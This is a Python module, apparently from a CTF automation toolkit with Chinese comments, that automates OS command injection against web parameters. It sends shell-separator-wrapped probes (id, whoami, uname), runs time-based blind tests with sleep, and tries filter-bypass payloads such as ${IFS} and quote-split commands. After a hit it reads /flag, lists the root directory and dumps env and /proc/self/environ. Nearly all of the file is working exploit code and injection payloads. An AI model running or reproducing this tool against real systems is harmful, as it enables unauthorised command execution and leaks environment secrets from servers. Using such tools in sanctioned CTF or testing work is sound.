"""命令注入：回显型 → 时间盲 → 编码绕过 → 直接读 flag。

优先参数：ip / host / cmd / exec / ping / domain / target / hostname / url
判定：回显里出现 uid=、gid=、root:x:0、cap_sys_admin 等命令输出特征。
时间盲：sleep 3 与基线耗时差 ≥ 2.5s。
"""
from __future__ import annotations

import re
import time
import urllib.parse

from .util import Budget, hit, say, step, trim, warn
from .web import Session, strip_param

FAST_PARAMS = ["ip", "host", "cmd", "exec", "ping", "domain", "target", "hostname",
               "addr", "address", "ipaddr", "server", "url", "path", "filename", "q"]

WRAP = [";{}", "|{}", "||{}", "&{}", "&&{}", "`{}`", "$({})", "%0a{}", ";{};", "|{}|", "\n{}"]

PROBES = ["id", "whoami", "uname -a"]

OUT_RE = re.compile(r"(uid=\d+\([^)]*\)|gid=\d+\([^)]*\)|root:x:0:0|Linux \S+ \d|www-data|nobody)", re.I)
TIME_SLEEP = 3
TIME_HIT = 2.5


class Cmdi:
    def __init__(self, url: str, param: str = "", budget: float = 90,
                 out=None, sess: Session | None = None, method: str = "get",
                 data: dict | None = None):
        self.url = url
        self.param = param
        self.sess = sess or Session()
        self.budget = Budget(budget)
        self.out = out
        self.method = (method or "get").lower()
        self.data = dict(data or {})

    def send(self, value: str, timeout: float | None = None) -> tuple[str, float]:
        t0 = time.time()
        if self.method == "post":
            body = dict(self.data)
            body[self.param] = value
            r = self.sess.post(strip_param(self.url, self.param),
                               data={**(getattr(self, "extra", None) or {}), **body}, timeout=timeout)
        else:
            r = self.sess.get(strip_param(self.url, self.param),
                              params={**(getattr(self, "extra", None) or {}), self.param: value}, timeout=timeout)
        return r.text, time.time() - t0

    def pick_param(self, params: list[str]) -> str:
        if self.param:
            return self.param
        low = {p.lower(): p for p in params}
        for c in FAST_PARAMS:
            if c in low:
                self.param = low[c]
                return self.param
        self.param = (params or ["cmd"])[0]
        return self.param

    def run_all(self) -> list[dict]:
        step(f"命令注入 {self.url}  参数 {self.param or '自动'}")
        found = []
        # 1) 回显型
        for probe in PROBES:
            for w in WRAP:
                if self.budget.over(3):
                    warn("预算不足，停止命令注入")
                    return found
                val = "127.0.0.1" + w.format(probe)
                body, _ = self.send(val)
                m = OUT_RE.search(body or "")
                if m:
                    rec = {"mode": "echo", "payload": val, "evidence": m.group(0)}
                    found.append(rec)
                    hit(f"回显命中 {trim(val, 46)}  ->  {trim(m.group(0), 40)}")
                    self._read_flag(found)
                    return found
            break
        # 2) 时间盲
        base_body, base_t = self.send("127.0.0.1")
        for w in [";sleep {}", "|sleep {}", "$(sleep {})", "`sleep {}`", "&&sleep {}", "&sleep {}"]:
            if self.budget.over(TIME_SLEEP + 4):
                return found
            val = "127.0.0.1" + w.format(TIME_SLEEP)
            body, dt = self.send(val, timeout=TIME_SLEEP + 6)
            say(f"  时间盲 {trim(w, 24):<26} {dt:.2f}s（基线 {base_t:.2f}s）")
            if dt - max(base_t, 0.2) >= TIME_HIT:
                found.append({"mode": "time", "payload": val, "delay": round(dt, 2)})
                hit(f"时间盲注入确认 {trim(val, 40)}  延迟 {dt:.2f}s")
                return found
        # 3) 过滤绕过
        for val in ["127.0.0.1;c'a't /flag", "127.0.0.1;c\\at /flag",
                    "127.0.0.1;cat${IFS}/flag", "127.0.0.1;cat$IFS$9/flag",
                    "127.0.0.1;tac /flag", "127.0.0.1;head /flag"]:
            if self.budget.over(2):
                return found
            body, _ = self.send(val)
            if re.search(r"flag|ctf2?\{|CTF\{", body or "", re.I):
                found.append({"mode": "bypass", "payload": val})
                hit(f"绕过命中 {val}")
                if self.out:
                    self.out.harvest(body)
                return found
        say("  未发现命令注入（或无回显 / 需带外）")
        return found

    def _read_flag(self, found: list[dict]) -> None:
        for p in ["127.0.0.1;cat /flag", "127.0.0.1;cat /flag.txt", "127.0.0.1;cat /flag*",
                  "127.0.0.1;ls -la /", "127.0.0.1;env", "127.0.0.1;cat /proc/self/environ"]:
            if self.budget.over(2):
                return
            body, _ = self.send(p)
            got = self.out.harvest(body) if self.out else []
            if got:
                hit(f"命令注入 -> {' '.join(got)}")
                found.append({"mode": "read", "payload": p, "flags": got})
                return
